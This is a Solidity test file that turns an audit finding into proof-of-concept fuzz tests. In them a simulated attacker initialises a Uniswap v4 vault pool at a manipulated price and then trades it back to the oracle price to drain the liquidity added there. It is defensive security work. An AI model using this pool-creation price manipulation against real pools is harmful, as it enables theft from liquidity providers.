// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {IPoolManager} from "@uniswap/v4-core/src/interfaces/IPoolManager.sol";
import {PoolIdLibrary} from "@uniswap/v4-core/src/types/PoolId.sol";
import {PoolKey} from "@uniswap/v4-core/src/types/PoolKey.sol";
import {StateLibrary} from "@uniswap/v4-core/src/libraries/StateLibrary.sol";
import {PoolSwapTest} from "@uniswap/v4-core/src/test/PoolSwapTest.sol";

import {UnwindLib} from "../../src/libs/UnwindLib.sol";
import {Units} from "../../src/libs/Units.sol";
import {RemoteBase} from "./RemoteBase.sol";

/// @notice Audit finding 13 (.solidity-auditor/runs/20261223-030250/full-report.md): the hook let anyone create the
///         vault's pool, at any price. Liquidity added there trades at that price, and whoever picked it takes that
///         liquidity for a fraction of its value.
/// @dev The stack as DeployRemote.s.sol leaves it: everything is bound, and the pool isn't created yet. The liquidity is
///      added directly, at the pool's own price: SeedPool.s.sol would move the pool back first (audit finding 11), but
///      nothing makes others use it. Every case runs in both token orders.
abstract contract PoolCreationBase is RemoteBase {
    using PoolIdLibrary for PoolKey;
    using StateLibrary for IPoolManager;

    address internal attacker = makeAddr("attacker");

    function setUp() public override {
        // RemoteBase deploys USDC, then NVDAx: start from a nonce that puts them in the order this case is about
        uint64 n = vm.getNonce(address(this));
        while (
            (vm.computeCreateAddress(address(this), n + 1) < vm.computeCreateAddress(address(this), n)) != _nvdaxFirst()
        ) ++n;
        vm.setNonce(address(this), n);
        super.setUp();
        assertEq(nvdax0, _nvdaxFirst());
    }

    /// @dev NVDAx is currency0.
    function _nvdaxFirst() internal pure virtual returns (bool);

    /// @dev Not here: creating the pool is what these tests are about.
    function _seedPool() internal override {}

    // ─── the issue ────────────────────────────────────────────────────────

    /// @dev Too high a price: the attacker sells a little stock for all of the liquidity's USDC.
    function testFuzz_poc_poolCreatedTooHigh_usdcIsTaken(uint256 times, uint256 usdcAmount) public {
        times = bound(times, 3, 1000);
        usdcAmount = bound(usdcAmount, 1000e6, 1_000_000e6);
        _createPool(attacker, START_PX * times);
        _addLiquidity(usdcAmount, 1000, bytes32(0));

        uint256 usdcInPool = usdc.balanceOf(address(pm));
        assertGt(usdcInPool, usdcAmount / 2, "it is in the attacker's pool");
        // they pay about 1/times of what they take; 2/times leaves room for the liquidity's range and the pool's fee
        assertGt(_tradeToOracle(), int256(usdcInPool - 2 * usdcInPool / times), "and the attacker takes it");
    }

    /// @dev Too low a price: the attacker buys all of the liquidity's stock for a little USDC.
    function testFuzz_poc_poolCreatedTooLow_stockIsTaken(uint256 times, uint256 usdcAmount) public {
        times = bound(times, 3, 1000);
        usdcAmount = bound(usdcAmount, 1000e6, 1_000_000e6);
        _createPool(attacker, START_PX / times);
        _addLiquidity(usdcAmount, 1000, bytes32(0));

        uint256 stockInPool = Units.value(nvdax.balanceOf(address(pm)), START_PX);
        assertGt(stockInPool, usdcAmount / 2, "it is in the attacker's pool");
        assertGt(_tradeToOracle(), int256(stockInPool - 2 * stockInPool / times), "and the attacker takes it");
    }

    // ─── helpers ──────────────────────────────────────────────────────────

    function _createPool(address who, uint256 price) internal {
        vm.prank(who);
        pm.initialize(key, UnwindLib.sqrtPriceAt(price, nvdax0));
    }

    /// @dev The attacker trades the vault's pool to HyperCore's price through the public router. Returns what they
    ///      gained, with NVDAx counted at that price.
    function _tradeToOracle() internal returns (int256) {
        uint160 target = UnwindLib.sqrtPriceAt(START_PX, nvdax0);
        (uint160 current,,,) = pm.getSlot0(key.toId());
        usdc.mint(attacker, 10_000_000e6);
        _mintNvdax(attacker, 1_000_000e18);
        uint256 held = _wealth(attacker);
        vm.startPrank(attacker);
        usdc.approve(address(swapRouter), type(uint256).max);
        nvdax.approve(address(swapRouter), type(uint256).max);
        swapRouter.swap(
            key,
            IPoolManager.SwapParams({zeroForOne: target < current, amountSpecified: -1e30, sqrtPriceLimitX96: target}),
            PoolSwapTest.TestSettings({takeClaims: false, settleUsingBurn: false}),
            ""
        );
        vm.stopPrank();
        return int256(_wealth(attacker)) - int256(held);
    }

    /// @dev What `who` holds, with NVDAx counted at HyperCore's price.
    function _wealth(address who) internal view returns (uint256) {
        return usdc.balanceOf(who) + Units.value(nvdax.balanceOf(who), START_PX);
    }
}

contract PoolCreationNvdaxFirstTest is PoolCreationBase {
    function _nvdaxFirst() internal pure override returns (bool) {
        return true;
    }
}

contract PoolCreationUsdcFirstTest is PoolCreationBase {
    function _nvdaxFirst() internal pure override returns (bool) {
        return false;
    }
}
